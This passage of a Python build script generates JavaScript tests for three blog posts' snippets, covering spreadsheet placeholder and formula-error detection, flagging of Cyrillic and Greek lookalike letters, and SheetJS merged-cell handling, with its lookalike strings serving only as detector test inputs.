  const placeholders = ["N/A", "n/a", " N / A ", "n.a.", "NA", "na", "None", "NULL", "nil", "NaN", "undefined", "Unknown",
    "TBD", "tba", "TBC", "(blank)", "(None)", "[blank]", "<null>", "N/A.", "None.", "N/A?", "TBD?", "Not applicable", "not available", "Not provided", "- -", ". . .", "#", "%", "@", "&", "-", "--", "\u2013", "\u2014", "?", "???", "...", ".", "/", "*", "_"];
  for (const v of placeholders) assert.strictEqual(cellStatus(v), "placeholder", JSON.stringify(v));
  assert.strictEqual(cellStatus(NaN), "placeholder");
  for (const v of ["", "   ", "\t", "\u00a0", "\u3000", null, undefined]) assert.strictEqual(cellStatus(v), "blank", JSON.stringify(v));
  const values = ["Nina", "NAB", "Anna", "none of the above", "Null Island Ltd", "0", 0, false, "false", "-5", "$", "+", "€",
    "#1", "#123", "#hashtag", "C#", "n/a/b", "N/A2", "~", "|", "x", "(Nina)", "Nan Li", "2026-11-19", new Date(Date.UTC(2026, 0, 5))];
  for (const v of values) assert.strictEqual(cellStatus(v), "value", JSON.stringify(v));
});
ok("ph: formula errors, including names not in the list", () => {
  for (const v of ["#N/A", "#n/a", "#REF!", "#DIV/0!", "#VALUE!", "#NAME?", "#NUM!", "#NULL!", "#GETTING_DATA", "#SPILL!", "#CALC!", " #REF! "])
    assert.strictEqual(cellStatus(v), "formula error", v);
  // The post says a hashtag that ends in "!" is reported as a formula error too.
  assert.strictEqual(cellStatus("#Hello!"), "formula error");
  assert.strictEqual(cellStatus("#help?"), "formula error");
  assert.strictEqual(cellStatus("*"), "placeholder");
  for (const v of ["#", "#!", "#1!", "#N/A N/A", "#REF! (see note)"]) assert.notStrictEqual(cellStatus(v), "formula error", v);
});
ok("ph: allowed values are exact and per column", () => {
  assert.strictEqual(cellStatus("NA", ["NA"]), "value");
  assert.strictEqual(cellStatus(" NA ", ["NA"]), "value");
  assert.strictEqual(checkRecords([{ rowNumber: 2, country: " NA " }], { country: { allowed: ["NA"] } }).rows[0].country, " NA ");
  assert.strictEqual(cellStatus("na", ["NA"]), "placeholder");
  assert.strictEqual(cellStatus("NA"), "placeholder");
  assert.strictEqual(cellStatus("", ["NA"]), "blank");
  assert.strictEqual(cellStatus("#N/A", ["NA"]), "formula error");
  assert.strictEqual(new Intl.DisplayNames("en", { type: "region" }).of("NA"), "Namibia");
});
ok("ph: known limits stated in the post", () => {
  // A zero width space is not trimmed and is not punctuation: clean invisible characters first.
  assert.strictEqual(cellStatus("\u200b"), "value");
  // Sentinel values are not placeholders.
  for (const v of ["0", "999", "1900-01-01", "x"]) assert.strictEqual(cellStatus(v), "value", v);
});
ok("ph: the example gives the output in its comments", () => {
  const src = %%PH_EXAMPLE_JSON%%;
  const got = new Function("checkRecords", "describe", src + "\nreturn { rows, problems, skipped, messages: problems.map(describe) };")(checkRecords, describe);
  assert.deepStrictEqual(got.messages, [
    'Row 2, phone: "n/a" was read as empty.',
    'Row 3, email: "N/A" is a placeholder, but this column is required.',
    'Row 4, country: is empty, but this column is required.',
    'Row 4, phone: "#REF!" is a formula error in the file. Fix it there and export again.',
  ]);
  const comment = src.slice(src.indexOf("// [")).split("\n").filter((l) => l.startsWith("//")).join("\n");
  for (const m of got.messages) assert(comment.includes(m), m);
  assert.deepStrictEqual(got.skipped, [5]);
  assert.strictEqual(got.rows.length, 3);
  assert.strictEqual(got.rows[0].phone, null);
  assert.strictEqual(got.rows[0].country, "NA");
  assert.deepStrictEqual(got.rows.map((r) => r.rowNumber), [2, 3, 4]);
  assert(/skipped;\s+\/\/ \[5\] /.test(src) && /rows\[0\]\.phone; \/\/ null/.test(src));
});
ok("ph: checkRecords edge cases", () => {
  const cols = { email: { required: true }, note: {} };
  // Header only, or only empty rows: one error, nothing to import.
  for (const records of [[], [{ rowNumber: 2, email: "", note: "  " }]]) {
    const r = checkRecords(records, cols);
    assert.deepStrictEqual(r.rows, []);
    assert.deepStrictEqual(r.problems.map(describe), ["The file has no data rows."]);
  }
  // A missing field counts as blank; a formula error in an optional column is still an error.
  const r = checkRecords([{ rowNumber: 7, note: "#VALUE!" }, { rowNumber: 8, email: "a@b.co", note: "-" }], cols);
  assert.deepStrictEqual(r.problems.map((p) => [p.row, p.field, p.status, p.level]),
    [[7, "email", "blank", "error"], [7, "note", "formula error", "error"], [8, "note", "placeholder", "note"]]);
  assert.strictEqual(describe(r.problems[0]), "Row 7, email: is empty, but this column is required.");
  // A row of placeholders is not skipped: someone typed them.
  const dashes = checkRecords([{ rowNumber: 3, email: "-", note: "-" }], cols);
  assert.deepStrictEqual(dashes.skipped, []);
  assert.deepStrictEqual(dashes.problems.map((p) => p.level), ["error", "note"]);
  // Real values are passed through unchanged (not trimmed, not converted).
  const kept = checkRecords([{ rowNumber: 2, email: " a@b.co ", note: 0 }], cols);
  assert.deepStrictEqual(kept.rows, [{ rowNumber: 2, email: " a@b.co ", note: 0 }]);
});
const phBook = (rows, errors = {}) => {
  const sheet = XLSX.utils.aoa_to_sheet(rows);
  for (const [address, code] of Object.entries(errors)) sheet[address] = { t: "e", v: code };
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, sheet, "Contacts");
  return XLSX.write(book, { type: "buffer", bookType: "xlsx" });
};
ok("ph: SheetJS %%XLSX_VERSION%%: sheet_to_json turns Excel error cells into empty cells", () => {
  assert.strictEqual(XLSX.version, "%%XLSX_VERSION%%");
  const bytes = phBook([["Email", "Phone"], ["ana@example.com", ""], ["bo@example.com", ""]], { B2: 0x17, B3: 0x2a });
  const sheet = XLSX.read(bytes).Sheets.Contacts;
  assert.deepStrictEqual([sheet.B2.t, sheet.B2.w, sheet.B3.w], ["e", "#REF!", "#N/A"]);
  assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { header: 1, defval: "" }).slice(1).map((r) => r[1]), ["", ""]);
  assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { header: 1, defval: "", raw: false }).slice(1).map((r) => r[1]), ["", ""]);
  assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { defval: null }).map((r) => r.Phone), [null, null]);
  // ...while sheet_to_csv writes the error text.
  assert.strictEqual(XLSX.utils.sheet_to_csv(sheet).split("\n")[1], "ana@example.com,#REF!");
});
ok("ph: SheetJS %%XLSX_VERSION%%: every error code it writes reads back as text the check finds", () => {
  const codes = [0x00, 0x07, 0x0f, 0x17, 0x1d, 0x24, 0x2a, 0x2b];
  const errors = Object.fromEntries(codes.map((code, i) => ["B" + (i + 2), code]));
  const rows = [["Email", "Phone"], ...codes.map((_, i) => ["u" + i + "@example.com", ""])];
  const records = readRecords(phBook(rows, errors), { Email: "email", Phone: "phone" });
  assert.deepStrictEqual(records.map((r) => r.phone), ["#NULL!", "#DIV/0!", "#VALUE!", "#REF!", "#NAME?", "#NUM!", "#N/A", "#GETTING_DATA"]);
  for (const r of records) assert.strictEqual(cellStatus(r.phone), "formula error", r.phone);
});
ok("ph: readRecords keeps row numbers, values and empty rows", () => {
  const bytes = phBook([["Email", "Country", "Ignored"], ["ana@example.com", "NA", "x"], [], ["N/A", "DE", ""], ["", 0, ""]]);
  const records = readRecords(bytes, { Email: "email", Country: "country" });
  assert.deepStrictEqual(records, [
    { rowNumber: 2, email: "ana@example.com", country: "NA" },
    { rowNumber: 3, email: "", country: "" },
    { rowNumber: 4, email: "N/A", country: "DE" },
    { rowNumber: 5, email: "", country: 0 },
  ]);
  const { problems, skipped } = checkRecords(records, { email: { required: true }, country: { required: true, allowed: ["NA"] } });
  assert.deepStrictEqual(skipped, [3]);
  assert.deepStrictEqual(problems.map((p) => [p.row, p.field, p.status]), [[4, "email", "placeholder"], [5, "email", "blank"]]);
  // An empty workbook sheet gives no records.
  const empty = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(empty, XLSX.utils.aoa_to_sheet([]), "S");
  assert.deepStrictEqual(readRecords(XLSX.write(empty, { type: "buffer", bookType: "xlsx" }), { Email: "email" }), []);
});
ok("ph: SheetJS %%XLSX_VERSION%%: CSV error text, with and without raw: true", () => {
  const csv = 'Email,Phone\nana@example.com,#N/A\nN/A,""\n"  ",-\n';
  const records = readRecords(Buffer.from(csv), { Email: "email", Phone: "phone" });
  assert.deepStrictEqual(records.map((r) => [r.email, r.phone]), [["ana@example.com", "#N/A"], ["N/A", ""], ["  ", "-"]]);
  // Without raw: true, SheetJS reads the text #N/A in a CSV as an error cell, and sheet_to_json drops it.
  const parsed = XLSX.read(Buffer.from(csv)).Sheets.Sheet1;
  assert.deepStrictEqual([parsed.B2.t, parsed.B2.w], ["e", "#N/A"]);
  assert.strictEqual(XLSX.utils.sheet_to_json(parsed, { defval: "" })[0].Phone, "");
  // With raw: true it stays a string.
  assert.strictEqual(XLSX.read(Buffer.from(csv), { raw: true }).Sheets.Sheet1.B2.t, "s");
  assert.deepStrictEqual(records.map((r) => cellStatus(r.phone)), ["formula error", "blank", "placeholder"]);
});
ok("ph: SheetJS %%XLSX_VERSION%%: sheet_to_json gives every error cell the defval, like an empty cell", () => {
  const codes = [0x00, 0x07, 0x0f, 0x17, 0x1d, 0x24, 0x2a, 0x2b];
  const errors = Object.fromEntries(codes.map((code, i) => ["B" + (i + 2), code]));
  const rows = [["Email", "Phone"], ...codes.map((_, i) => ["u" + i + "@example.com", ""])];
  const sheet = XLSX.read(phBook(rows, errors)).Sheets.Contacts;
  for (const raw of [true, false]) {
    // #NULL! (code 0) comes back as null even with defval: "".
    const withEmpty = codes.map((code) => (code === 0 ? null : ""));
    assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { defval: "", raw }).map((r) => r.Phone), withEmpty);
    assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { defval: null, raw }).map((r) => r.Phone), codes.map(() => null));
    assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { header: 1, defval: "", raw }).slice(1).map((r) => r[1]), withEmpty);
  }
});
ok("ph: readRecords ignores headers that are Object.prototype names", () => {
  const records = readRecords(phBook([["Email", "constructor", "toString"], ["a@b.co", "x", "y"]]), { Email: "email" });
  assert.deepStrictEqual(records, [{ rowNumber: 2, email: "a@b.co" }]);
});
ok("ph: SheetJS %%XLSX_VERSION%%: raw: true keeps CSV text; without it values are converted", () => {
  const csv = Buffer.from("Phone,Active\n0123,TRUE\n");
  const plain = XLSX.read(csv).Sheets.Sheet1;
  assert.deepStrictEqual([plain.A2.v, plain.B2.v], [123, true]);
  const records = readRecords(csv, { Phone: "phone", Active: "active" });
  assert.deepStrictEqual(records, [{ rowNumber: 2, phone: "0123", active: "TRUE" }]);
});
ok("ph: snippets have no invisible characters", () => {
  for (const s of %%PH_ALL_JSON%%) assert(!/[\u00A0\u00AD\u200B-\u200F\u2028\u2029\u202F\u2060\u3000\uFEFF]/.test(s));
});
}
"""
_ph_sheetjs_cjs = PH_SHEETJS.replace('// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from "xlsx";\n', '')
assert _ph_sheetjs_cjs != PH_SHEETJS
PH_TESTS = PH_TESTS.replace("%%PH_SHEETJS_CJS%%", _ph_sheetjs_cjs)
for _k in _ph_names:
    PH_TESTS = PH_TESTS.replace("%%" + _k + "%%", globals()[_k])
    PH_TESTS = PH_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
PH_TESTS = PH_TESTS.replace("%%PH_TABLE_JSON%%", _json.dumps(_ph_table))
PH_TESTS = PH_TESTS.replace("%%PH_ALL_JSON%%", _json.dumps([globals()[k] for k in _ph_names]))
PH_TESTS = PH_TESTS.replace("%%XLSX_VERSION%%", "0.20.3")
out += PH_TESTS
# --- blog/detect-lookalike-cyrillic-greek-letters-javascript ---
_lk_names = ["LK_PROBLEM", "LK_SCRIPTS", "LK_CHECK", "LK_USE", "LK_EXAMPLE"]
_lk_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/detect-lookalike-cyrillic-greek-letters-javascript.html")).read()
# The table in the post: data-input holds the value as JS escapes; the cells hold what the post claims.
_lk_table = []
for _inp, _row in _re.findall(r'<tr class="lk" data-input="([^"]*)">(.*?)</tr>', _lk_post, _re.S):
    _cells = [_html.unescape(_re.sub(r"<[^>]+>", "", c)).strip() for c in _re.findall(r"<td>(.*?)</td>", _row, _re.S)]
    _lk_table.append([_inp.encode().decode("unicode_escape"), _cells])
assert len(_lk_table) == 12, len(_lk_table)
# Character names the post relies on.
assert _ud.name("\u0430") == "CYRILLIC SMALL LETTER A" and _ud.name("\u0410") == "CYRILLIC CAPITAL LETTER A"
assert _ud.name("\u0408") == "CYRILLIC CAPITAL LETTER JE" and _ud.name("\u042f") == "CYRILLIC CAPITAL LETTER YA"
assert _ud.name("\u039a") == "GREEK CAPITAL LETTER KAPPA" and _ud.name("\u039c") == "GREEK CAPITAL LETTER MU"
assert _ud.name("\ua4ee") == "LISU LETTER A" and _ud.name("\u2013") == "EN DASH" and _ud.name("\u0301") == "COMBINING ACUTE ACCENT"
assert _ud.name("\u30fc") == "KATAKANA-HIRAGANA PROLONGED SOUND MARK" and _ud.name("\U0001D400") == "MATHEMATICAL BOLD CAPITAL A"
LK_TESTS = r"""
// --- blog/detect-lookalike-cyrillic-greek-letters-javascript ---
{
%%LK_SCRIPTS%%
%%LK_CHECK%%
%%LK_USE%%
const evalLine = (line) => new Function("typed", "imported", "return " + line.split(";")[0])("paypal", "p\u0430yp\u0430l");
ok("lk: the problem lines give what the comments say", () => {
  const lines = %%LK_PROBLEM_JSON%%.split("\n").filter((l) => /^(imported|\/)/.test(l));
  assert.strictEqual(lines.length, 4);
  for (const line of lines) assert.strictEqual(evalLine(line), / \/\/ true/.test(line), line);
});
ok("lk: the table in the post matches the functions", () => {
  for (const [input, [shown, , resolved, text, id]] of %%LK_TABLE_JSON%%) {
    assert.strictEqual(shown, input);
    const r = resolvedScripts(input);
    assert.strictEqual(resolved, r === null ? "any" : r.length === 0 ? "none: mixed" : r.join(", "), input);
    assert.strictEqual(text, checkText(input)?.marked ?? "ok", input);
    assert.strictEqual(id, checkId(input) ? "flagged" : "ok", input);
  }
});
ok("lk: the example prints what its comment says", () => {
  const src = %%LK_EXAMPLE_JSON%%;
  const got = new Function("checkRecords", "return " + src.split("\n// [")[0].trim().replace(/;$/, ""))(checkRecords);
  const comment = src.split("\n").filter((l) => l.startsWith("//")).map((l) => l.slice(3)).join("\n");
  assert.deepStrictEqual(got, eval(comment));
  assert.strictEqual(got.length, 4);
});
ok("lk: UTS #39 table 1a examples and the cases in the text", () => {
  assert.deepStrictEqual(resolvedScripts("Circle"), ["Latin"]);
  assert.deepStrictEqual(resolvedScripts("\u0421ir\u0441l\u0435"), []);
  assert.deepStrictEqual(resolvedScripts("\u0421\u0456\u0433\u0441\u04c0\u0435"), ["Cyrillic"]);
  assert.deepStrictEqual(resolvedScripts("Circ1e"), ["Latin"]);
  assert.deepStrictEqual(resolvedScripts("\u3006\u5207"), ["Han", "Han with Bopomofo", "Japanese", "Korean"]);
  assert.deepStrictEqual(resolvedScripts("\u306d\u30ac"), ["Japanese"]);
  assert.strictEqual(resolvedScripts("123-45"), null);
  assert.strictEqual(resolvedScripts(""), null);
  // Digits, punctuation, spaces and emoji count as any script.
  for (const c of ["1", "-", " ", "!", "\u{1F600}", "\u2013"]) assert.strictEqual(scriptsOf(c), null, c);
  // The long vowel mark: Script is Common, Script_Extensions Hiragana and Katakana.
  assert(/\p{Script=Common}/u.test("\u30fc") && !/\p{Script=Hiragana}/u.test("\u30fc"));
  assert(/\p{Script_Extensions=Hiragana}/u.test("\u30fc") && /\p{Script_Extensions=Katakana}/u.test("\u30fc"));
  assert.deepStrictEqual(scriptsOf("\u30fc"), ["Hiragana", "Katakana", "Japanese"]);
  assert.deepStrictEqual(resolvedScripts("\u30bf\u30fc\u30e0"), ["Katakana", "Japanese"]);
  // A script that is not listed is Other, and mixed next to Latin.
  assert(/\p{Script=Lisu}/u.test("\ua4ee"));
  assert.deepStrictEqual(scriptsOf("\ua4ee"), ["Other"]);
  assert.strictEqual(checkText("\ua4eepple").marked, "[\ua4ee]pple");
  // Two different unlisted scripts are taken as one (the limit the post states).
  assert(/\p{Script=Ethiopic}/u.test("\u1200"));
  assert.strictEqual(checkText("\u1200\ua4ee"), null);
  // The cache returns the same answer.
  assert.strictEqual(scriptsOf("\u0430"), scriptsOf("\u0430"));
});
ok("lk: checkText checks the whole value", () => {
  assert.strictEqual(checkText("Toys-\u042f-Us").marked, "Toys-[\u042f]-Us");
  assert.strictEqual(checkText("\u0408. Smith").marked, "[\u0408]. Smith");
  assert.strictEqual(checkText("John \u0410. Smith").marked, "John [\u0410]. Smith");
  assert.strictEqual(checkText("\u0410-1 Plumbing").marked, "[\u0410]-1 Plumbing");
  assert.deepStrictEqual(checkText("\u0410\u043d\u043d\u0430 Petrova").odd, ["U+0410 Cyrillic", "U+043D Cyrillic", "U+0430 Cyrillic"]);
  const circle = checkText("\u0421ir\u0441l\u0435");
  assert.deepStrictEqual([circle.main, circle.marked], ["Latin", "[\u0421]ir[\u0441]l[\u0435]"]);
  assert.deepStrictEqual(circle.odd, ["U+0421 Cyrillic", "U+0441 Cyrillic", "U+0435 Cyrillic"]);
  for (const v of [null, undefined, "", 42, "Circle", "\u0410\u043d\u043d\u0430 \u041f\u0435\u0442\u0440\u043e\u0432\u0430", "\u0395\u03bb\u03ad\u03bd\u03b7"]) assert.strictEqual(checkText(v), null, v);
});
ok("lk: checkText allows Latin with Japanese, Korean and Chinese, but not more", () => {
  for (const v of ["T\u30b7\u30e3\u30c4", "iPhone\u7528", "\u65e5\u672c\u8a9eabc", "\u30e4\u30de\u30c0taro", "\u5c71\u7530 \u592a\u90ce \u3084\u307e\u3060 \u30e4\u30de\u30c0\u3055\u3093", "K\ud31d", "\u3105\u3106\u6f22\u5b57abc"]) assert.strictEqual(checkText(v), null, v);
  assert.deepStrictEqual(resolvedScripts("T\u30b7\u30e3\u30c4"), []);
  assert.strictEqual(checkText("\u042f\u30b7").main, "Cyrillic");
  assert.strictEqual(checkText("T\u30b7\u03b1").marked, "T\u30b7[\u03b1]");
  assert(checkText("\ud55c\u3072")); // Korean with Japanese is mixed
  assert.strictEqual(checkText("T\u30b7\u30e3\u30c4\u0430").marked, "T\u30b7\u30e3\u30c4[\u0430]");
  assert.strictEqual(checkText("T\ud55c\u30b7").marked, "T[\ud55c]\u30b7");
  // Digits from other scripts belong to that script.
  assert.strictEqual(checkText("abc\u0660").marked, "abc[\u0660]");
  assert.deepStrictEqual(checkText("abc\u0660").odd, ["U+0660 Arabic"]);
});
ok("lk: preferred decides the main script whenever the text uses it", () => {
  const greek = checkText("\u0391\u0392C-123");
  assert.deepStrictEqual([greek.main, greek.marked, greek.odd], ["Latin", "[\u0391][\u0392]C-123", ["U+0391 Greek", "U+0392 Greek"]]);
  assert.strictEqual(checkText("\u0391\u0392C-123", "Greek").marked, "\u0391\u0392[C]-123");
  assert.strictEqual(checkText("\u041co\u0441\u043a\u0432\u0430", "Cyrillic").marked, "\u041c[o]\u0441\u043a\u0432\u0430");
  assert.strictEqual(checkText("\u041co\u0441\u043a\u0432\u0430").marked, "[\u041c]o[\u0441][\u043a][\u0432][\u0430]");
  assert.strictEqual(checkText("\u0410\u043d\u043d\u0430 Petrova", "Cyrillic").marked, "\u0410\u043d\u043d\u0430 [P][e][t][r][o][v][a]");
  // No character in preferred: the majority wins.
  assert.strictEqual(checkText("\u0391\u0392\u0393\u0416").main, "Greek");
  assert.strictEqual(checkText("\u0421ir\u0441l\u0435", "Cyrillic").marked, "\u0421[i][r]\u0441[l]\u0435");
});
ok("lk: checkId flags every character that is not ASCII", () => {
  for (const v of ["ana@example.com", "AB-123", "", null, undefined, 12345]) assert.strictEqual(checkId(v), null, v);
  assert.deepStrictEqual(checkId("p\u0430yp\u0430l"), { marked: "p[\u0430]yp[\u0430]l", odd: ["U+0430 Cyrillic"] });
  assert.deepStrictEqual(checkId("AB\u201312").odd, ["U+2013 Common"]);
  assert.deepStrictEqual(checkId("anna@m\u00fcnchen.de").odd, ["U+00FC Latin"]);
  assert.deepStrictEqual(checkId("\u3006\u5207").odd, ["U+3006 Han", "U+5207 Han"]);
  assert.deepStrictEqual(checkId("a\u{1F600}").marked, "a[\u{1F600}]");
  assert.deepStrictEqual(checkId("\ua4ee1").odd, ["U+A4EE Other"]);
  assert.deepStrictEqual(checkId("Jose\u0301").odd, ["U+0301 combining mark"]);
  // Control characters are not above U+007F, so they pass.
  assert.strictEqual(checkId("a\tb\u0000"), null);
  // Latin M in a Cyrillic word: with the default, the Cyrillic letters are marked.
  assert.strictEqual(checkText("M\u043e\u0441\u043a\u0432\u0430").marked, "M[\u043e][\u0441][\u043a][\u0432][\u0430]");
  // Full-width letters are Latin but not ASCII: NFKC first, then they pass.
  assert(checkId("\uff21\uff22-1"));
  assert.strictEqual(checkId("\uff21\uff22-1".normalize("NFKC")), null);
});
ok("lk: NFKC composes accents and styled letters, and leaves the lookalikes alone", () => {
  assert.strictEqual("Jose\u0301".normalize("NFKC"), "Jos\u00e9");
  assert.strictEqual("\u{1D400}pple".normalize("NFKC"), "Apple");
  assert.strictEqual(checkText("\u{1D400}pple"), null);
  for (const s of ["bo@ex\u0430mple.com", "\u0410cme", "\u039a\u039c-7", "p\u0430yp\u0430l", "\u0421ir\u0441l\u0435", "\u0408. Smith"]) assert.strictEqual(s.normalize("NFKC"), s);
});
ok("lk: checkRecords skips unlisted columns and missing values", () => {
  assert.deepStrictEqual(checkRecords([{ rowNumber: 2, email: "ana@example.com", note: "p\u0430yp\u0430l" }, { rowNumber: 3 }]), []);
  assert.deepStrictEqual(checkRecords([{ rowNumber: 7, name: "\u041co\u0441\u043a\u0432\u0430" }], "Cyrillic"), ['Row 7, name: "\u041c[o]\u0441\u043a\u0432\u0430" mixes Cyrillic with U+006F Latin.']);
});
ok("lk: the Unicode version the post names", () => assert.strictEqual(process.versions.unicode, "17.0"));
ok("lk: snippets have no invisible characters", () => {
  for (const s of %%LK_ALL_JSON%%) assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
  // The lookalike letters in code are written as escapes, so the code shows them.
  for (const s of %%LK_ALL_JSON%%) assert(!/[\u0370-\u04ff]/.test(s.split("\n").filter((l) => !l.startsWith("//")).join("\n")));
});
}
"""
for _k in _lk_names:
    LK_TESTS = LK_TESTS.replace("%%" + _k + "%%", globals()[_k])
    LK_TESTS = LK_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
LK_TESTS = LK_TESTS.replace("%%LK_TABLE_JSON%%", _json.dumps(_lk_table))
LK_TESTS = LK_TESTS.replace("%%LK_ALL_JSON%%", _json.dumps([globals()[k] for k in _lk_names]))
out += LK_TESTS

# --- blog/fill-merged-cells-excel-import-sheetjs ---
_md_names = ["MD_PROBLEM", "MD_READ", "MD_FILL", "MD_TABLE", "MD_EXAMPLE", "MD_PROBLEMS"]
MD_TESTS = r"""
// --- blog/fill-merged-cells-excel-import-sheetjs ---
{
const XLSX = require(process.env.XLSX_MODULE || "xlsx");
const fs = require("fs");
const path = require("path");
%%MD_READ_CJS%%
%%MD_FILL%%
%%MD_TABLE%%
// tests/fixtures/orders-merged.xlsx was written by openpyxl 3.1.5 (tools/make_orders_fixture.py).
const ordersBytes = fs.readFileSync(path.join(__dirname, "fixtures", "orders-merged.xlsx"));
const mdBook = (rows, merges, origin) => {
  const sheet = XLSX.utils.aoa_to_sheet(rows, origin ? { origin } : undefined);
  if (origin) sheet["!ref"] = XLSX.utils.encode_range({ s: XLSX.utils.decode_cell(origin), e: XLSX.utils.decode_range(sheet["!ref"]).e });
  sheet["!merges"] = merges.map((a) => XLSX.utils.decode_range(a));
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, sheet, "S");
  return XLSX.write(book, { type: "buffer", bookType: "xlsx" });
};
const text = (list) => list.map((p) => `${p.range}: ${p.reason}`);
const show = (v) => typeof v === "string" ? "'" + v + "'" : String(v);
// Runs "expr; // result" lines from a snippet and compares the printed result.
const checkLines = (src, scope) => {
  const lines = src.split("\n").filter((l) => l && !l.startsWith("//"));
  const setup = lines.filter((l) => l.startsWith("const ")).join("\n");
  let checked = 0;
  for (const line of lines.filter((l) => !l.startsWith("const "))) {
    const m = /^(.*?);\s*\/\/ (.*?)(\s{2,}\(.*\))?$/.exec(line);
    const names = Object.keys(scope);
    const got = new Function(...names, setup + "\nreturn (" + m[1] + ");")(...Object.values(scope));
    assert.strictEqual(show(got), m[2].trim(), line);
    checked++;
  }
  return checked;
};

ok("md: SheetJS %%XLSX_VERSION%%: the problem lines give what the comments say", () => {
  assert.strictEqual(XLSX.version, "%%XLSX_VERSION%%");
  const workbook = XLSX.read(ordersBytes);
  assert.strictEqual(checkLines(%%MD_PROBLEM_JSON%%, { XLSX, workbook }), 4);
  // Only the first cell of each merge holds a value in the file.
  const sheet = workbook.Sheets.Orders;
  for (const a of ["A3", "A4", "B6", "D6"]) assert.strictEqual(sheet[a], undefined, a);
  assert.strictEqual(sheet.A2.v, "North");
});
ok("md: the example gives the output in its comments", async () => {
  const file = { arrayBuffer: async () => ordersBytes.buffer.slice(ordersBytes.byteOffset, ordersBytes.byteOffset + ordersBytes.length) };
  const src = %%MD_EXAMPLE_JSON%%;
  const body = src.slice(0, src.indexOf("\n\nrecords.map"));
  const got = await new Function("readMergedTable", "file", "return (async () => {" + body + "\nreturn table; })();")(readMergedTable, file);
  const rows = got.records.map((r) => `${r.row}: ${r.values.Region}, ${r.values.Rep}`);
  assert.deepStrictEqual(rows, ["2: North, Ana", "3: North, Bo", "4: North, Cy", "5: South, Di"]);
  for (const r of rows) assert(src.includes("'" + r + "'"), r);
  const notes = text(got.notes);
  assert.deepStrictEqual(notes, ['A2:A4: "North" copied into A3, A4', 'A6:D6: row 6 skipped: "Note: amounts in EUR" spans the table']);
  for (const n of notes) assert(src.includes("'" + n + "'"), n);
  assert.deepStrictEqual(got.problems, []);
  assert.deepStrictEqual(got.columns, ["Region", "Rep", "Invoice", "Amount"]);
  assert.deepStrictEqual(got.records[1].values, { Region: "North", Rep: "Bo", Invoice: "INV-2", Amount: 90 });
  // The catch branch: a CSV is refused with the message in the example.
  const csv = { arrayBuffer: async () => new TextEncoder().encode("Region,Rep\nNorth,Ana\n").buffer };
  const quiet = console.error; console.error = () => {};
  const bad = await new Function("readMergedTable", "file", "return (async () => {" + body + "\nreturn table; })();")(readMergedTable, csv);
  console.error = quiet;
  assert.deepStrictEqual(text(bad.problems), ["null: the file could not be read as .xlsx"]);
});
ok("md: a file SheetJS writes reads the same as the openpyxl file", () => {
  const bytes = mdBook([["Region", "Rep", "Invoice", "Amount"], ["North", "Ana", "INV-1", 100], ["", "Bo", "INV-2", 90],
    ["", "Cy", "INV-3", 70], ["South", "Di", "INV-4", 60], ["Note: amounts in EUR", "", "", ""]], ["A2:A4", "A6:D6"]);
  assert.deepStrictEqual(readMergedTable(bytes), readMergedTable(ordersBytes));
});
const invoices = () => mdBook([["Customer", "Invoice", "Line", "Amount"], ["Acme", "INV-7", "Licence", 150],
  ["", "INV-7", "Shipping", ""], ["Bolt", "Paid by card, see note", "", 40]], ["A2:A3", "D2:D3", "B4:C4"]);
ok("md: the invoices example gives the output in its comments", () => {
  const t = readMergedTable(invoices());
  const src = %%MD_PROBLEMS_JSON%%;
  const probs = text(t.problems);
  assert.deepStrictEqual(probs, ["D2:D3: covers 2 rows; 150 is read into D2 only", 'B4:C4: covers 2 columns; "Paid by card, see note" is read into B4 only']);
  for (const p of probs) assert(src.includes("'" + p + "'"), p);
  assert.deepStrictEqual(t.records[1].values, { Customer: "Acme", Invoice: "INV-7", Line: "Shipping", Amount: "" });
  assert(src.includes("records[1].values; // { Customer: 'Acme', Invoice: 'INV-7', Line: 'Shipping', Amount: '' }"));
  assert.deepStrictEqual(text(t.notes), ['A2:A3: "Acme" copied into A3']);
  assert.deepStrictEqual(t.records.map((r) => r.values.Amount), [150, "", 40]);
});
ok("md: decision table, one case per row", () => {
  const H = ["Region", "Rep", "Amount", "Note"];
  const run = (rows, merges) => readMergedTable(mdBook([H, ...rows], merges));
  // Text in one column: copied down. Also in a value column ("TBD").
  const tbd = run([["North", "Ana", "TBD", ""], ["", "Bo", "", ""]], ["A2:A3", "C2:C3"]);
  assert.deepStrictEqual(tbd.records.map((r) => [r.values.Region, r.values.Amount]), [["North", "TBD"], ["North", "TBD"]]);
  assert.deepStrictEqual(text(tbd.notes), ['A2:A3: "North" copied into A3', 'C2:C3: "TBD" copied into C3']);
  // A number, a date and a boolean in one column: kept in the first row, reported.
  const num = run([["North", "Ana", 100, ""], ["North", "Bo", "", ""]], ["C2:C3"]);
  assert.deepStrictEqual(num.records.map((r) => r.values.Amount), [100, ""]);
  assert.deepStrictEqual(text(num.problems), ["C2:C3: covers 2 rows; 100 is read into C2 only"]);
  const date = run([["North", "Ana", new Date(Date.UTC(2026, 0, 5)), ""], ["North", "Bo", "", ""]], ["C2:C3"]);
  assert.strictEqual(typeof date.records[0].values.Amount, "number"); // a serial number with raw: true
  assert.strictEqual(date.problems.length, 1);
  const bool = run([["North", "Ana", true, ""], ["North", "Bo", "", ""]], ["C2:C3"]);
  assert.deepStrictEqual(text(bool.problems), ["C2:C3: covers 2 rows; true is read into C2 only"]);
  // Text across the whole table: rows skipped with a note. Over two rows: both rows.
  const title = run([["Europe", "", "", ""], ["North", "Ana", 1, ""], ["Total in EUR", "", "", ""], ["", "", "", ""]], ["A2:D2", "A4:D5"]);
  assert.deepStrictEqual(title.records.map((r) => r.row), [3]);
